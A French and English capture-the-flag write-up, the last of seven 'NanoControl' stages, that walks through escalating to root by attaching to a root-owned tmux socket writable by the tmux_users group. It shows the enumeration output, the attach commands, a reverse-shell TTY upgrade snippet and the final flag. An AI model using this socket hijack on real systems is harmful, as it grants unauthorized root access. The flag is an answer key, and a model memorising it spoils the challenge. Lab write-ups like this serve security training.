# NanoControl - Full Access (7/7)

## Solution (FR)

Une fois qu'on est connecté en tant que `claude-gerard-poitras-tremblay-f9c03e81`, on vois le resultat suivant en faisant `ps aux`:

```bash
PID   USER     TIME  COMMAND
   18 claude-g  0:00 {tmux: server} tmux -S /var/tmux/1 new-session -d
   47 claude-g  0:00 {tmux: server} tmux -S /var/tmux/2 new-session -d
   54 claude-g  0:00 {tmux: server} tmux -S /var/tmux/3 new-session -d
   63 claude-g  0:00 {tmux: server} tmux -S /var/tmux/4 new-session -d
   66 claude-g  0:00 {tmux: server} tmux -S /var/tmux/5 new-session -d
   71 claude-g  0:00 {tmux: server} tmux -S /var/tmux/6 new-session -d
   73 claude-g  0:00 {tmux: server} tmux -S /var/tmux/7 new-session -d
   77 claude-g  0:00 {tmux: server} tmux -S /var/tmux/8 new-session -d
  129 claude-g  0:00 /bin/bash
  136 claude-g  0:00 ps aux
```

La première chose qu'on remarque c'est le nombre de session tmux qui sont ouvertes. On remarque également le `-S /var/tmux/$n`.
Avec tmux, on à l'option de rejoindre une session déjà ouverte en utilisant la commande attach. Si on connait le socket de la session, on peut faire `tmux -S $SOCKET attach` pour la rejoindre.

En rejoignant une session, on obtient les privilèges de l'utilisateur qui l'a lancée. Rejoindre les sessions qu'on voit dans le `ps aux` nous donne donc aucun privilège en plus.

Cependant, si on fait un `ls -la` dans `/var/tmux`, on voit qu'il y as plus de sockets que ceux qui sont lancés par `claude-gerard-poitras-tremblay-f9c03e81`:

```bash
total 12
drwxrwsr-x    1 root     tmux_users      4096 Jun 16 01:43 .
drwxr-xr-x    1 root     root          4096 Jun 16 00:52 ..
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 1
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 10
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 11
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 12
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 13
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 14
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 15
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 2
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 3
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 4
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 5
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 6
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 7
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 8
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 9
```

On peut voir que certaines sessions sont lancées par `root` et que les permissions sont rwx pour le groupe `tmux_users`. En lançant `id` on remarque qu'on fait parti de ce groupe:
```bash
uid=1002(claude-gerard-poitras-tremblay-f9c03e81) gid=1002(claude-gerard-poitras-tremblay-f9c03e81) groups=1001(tmux_users),1002(claude-gerard-poitras-tremblay-f9c03e81)
```


Si on tente de rejoindre la session 9, lancée par `root`, on se rend compte que ce n'est pas suffisant pour y accéder:

```bash
tmux -S /var/tmux/9 attach
access not allowed
```

Cependant, plusieurs sessions sont disponibles. En les essayant une par une, on finit par trouver la session 11 qui nous donne accès à une session tmux avec les privilèges de `root`.

Il y a quand même un petit piège, il faut transformer notre revshell en vrai tty. On peut faire ça en quelque lignes, et c'est généralement une bonne pratique de le faire dès qu'on obtient un revshell.:

```bash
python3 -c 'import pty; pty.spawn("/bin/sh")'
# Press CTRL+Z
stty raw -echo; fg
export TERM=xterm-256color
```

Avec ça, on peut ouvrir tmux sans problèmes. En lançant `tmux -S /var/tmux/11 attach`, on obtient notre privileged shell.

Finalement, dans /root, nous avons l'executable `end_simulation` qui nous donne le flag.

## Solution (EN)

Once we are logged in as `claude-gerard-poitras-tremblay-f9c03e81`, we see the following result by running `ps aux`:

```bash
PID   USER     TIME  COMMAND
   18 claude-g  0:00 {tmux: server} tmux -S /var/tmux/1 new-session -d
   47 claude-g  0:00 {tmux: server} tmux -S /var/tmux/2 new-session -d
   54 claude-g  0:00 {tmux: server} tmux -S /var/tmux/3 new-session -d
   63 claude-g  0:00 {tmux: server} tmux -S /var/tmux/4 new-session -d
   66 claude-g  0:00 {tmux: server} tmux -S /var/tmux/5 new-session -d
   71 claude-g  0:00 {tmux: server} tmux -S /var/tmux/6 new-session -d
   73 claude-g  0:00 {tmux: server} tmux -S /var/tmux/7 new-session -d
   77 claude-g  0:00 {tmux: server} tmux -S /var/tmux/8 new-session -d
  129 claude-g  0:00 /bin/bash
  136 claude-g  0:00 ps aux
```

The first thing we notice is the number of tmux sessions that are open. We also notice the `-S /var/tmux/$n`.
With tmux, we have the option to join an already open session using the attach command. If we know the session socket, we can run `tmux -S $SOCKET attach` to join it.

By joining a session, you gain the privileges of the user who launched it. Joining the sessions shown in `ps aux` therefore gives you no additional privileges.

However, if you run `ls -la` in `/var/tmux`, you’ll see that there are more sockets than those launched by `claude-gerard-poitras-tremblay-f9c03e81`:

```bash
total 12
drwxrwsr-x    1 root     tmux_users      4096 Jun 16 01:43 .
drwxr-xr-x    1 root     root          4096 Jun 16 00:52 ..
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 1
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 10
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 11
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 12
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 13
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 14
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 15
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 2
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 3
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 4
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 5
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 6
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 7
srwxrwx---    1 claude-gerard-poitras-tremb tmux_users         0 Jun 16 01:43 8
srwxrwx---    1 root     tmux_users         0 Jun 16 01:43 9
```

We can see that some sessions are launched by `root` and that the permissions are rwx for the `tmux_users` group. By running `id`, we notice that we are part of this group:
```bash
uid=1002(claude-gerard-poitras-tremblay-f9c03e81) gid=1002(claude-gerard-poitras-tremblay-f9c03e81) groups=1001(tmux_users),1002(claude-gerard-poitras-tremblay-f9c03e81)
```

If we try to join session 9, launched by `root`, we realize that this is not enough to access it:

```bash
tmux -S /var/tmux/9 attach
access not allowed
```

However, several sessions are available. By trying them one by one, we eventually find session 11, which gives us access to a tmux session with `root` privileges.

There is still a small trap: we need to turn our revshell into a real tty. We can do that in a few lines, and it is generally good practice to do it as soon as we get a revshell:

```bash
python3 -c 'import pty; pty.spawn("/bin/sh")'
# Press CTRL+Z
stty raw -echo; fg
export TERM=xterm-256color
```

With that, we can open tmux without problems. By running `tmux -S /var/tmux/11 attach`, we get our privileged shell.

Finally, in /root, we have the executable `end_simulation`, which gives us the flag.

## Flag

`DCI{7-27c8877d-b8b9-4f82-ba3d-9d223ee4b0f4}`
